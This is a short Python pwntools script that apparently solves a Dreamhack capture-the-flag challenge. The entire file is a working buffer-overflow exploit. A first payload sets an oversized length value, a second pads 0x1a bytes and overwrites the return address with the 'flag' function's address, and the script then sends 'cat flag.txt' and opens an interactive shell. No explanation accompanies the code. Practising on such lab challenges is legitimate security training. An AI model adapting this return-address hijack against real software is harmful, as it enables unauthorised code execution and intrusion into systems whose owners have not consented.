from pwn import *

context.arch = "amd64"

p = remote("host1.dreamhack.games", 23382)
e = ELF("./chall")

flag = e.symbols["flag"]

payload1  = b"cherry"
payload1 += b"A" * 6
payload1 += p32(0x100)

p.recvuntil(b"Menu: ")
p.send(payload1)

payload2  = b"B" * 0x1a
payload2 += p64(flag)

p.recvuntil(b"Is it cherry?: ")
p.send(payload2)

p.sendline(b"cat flag.txt")
p.interactive()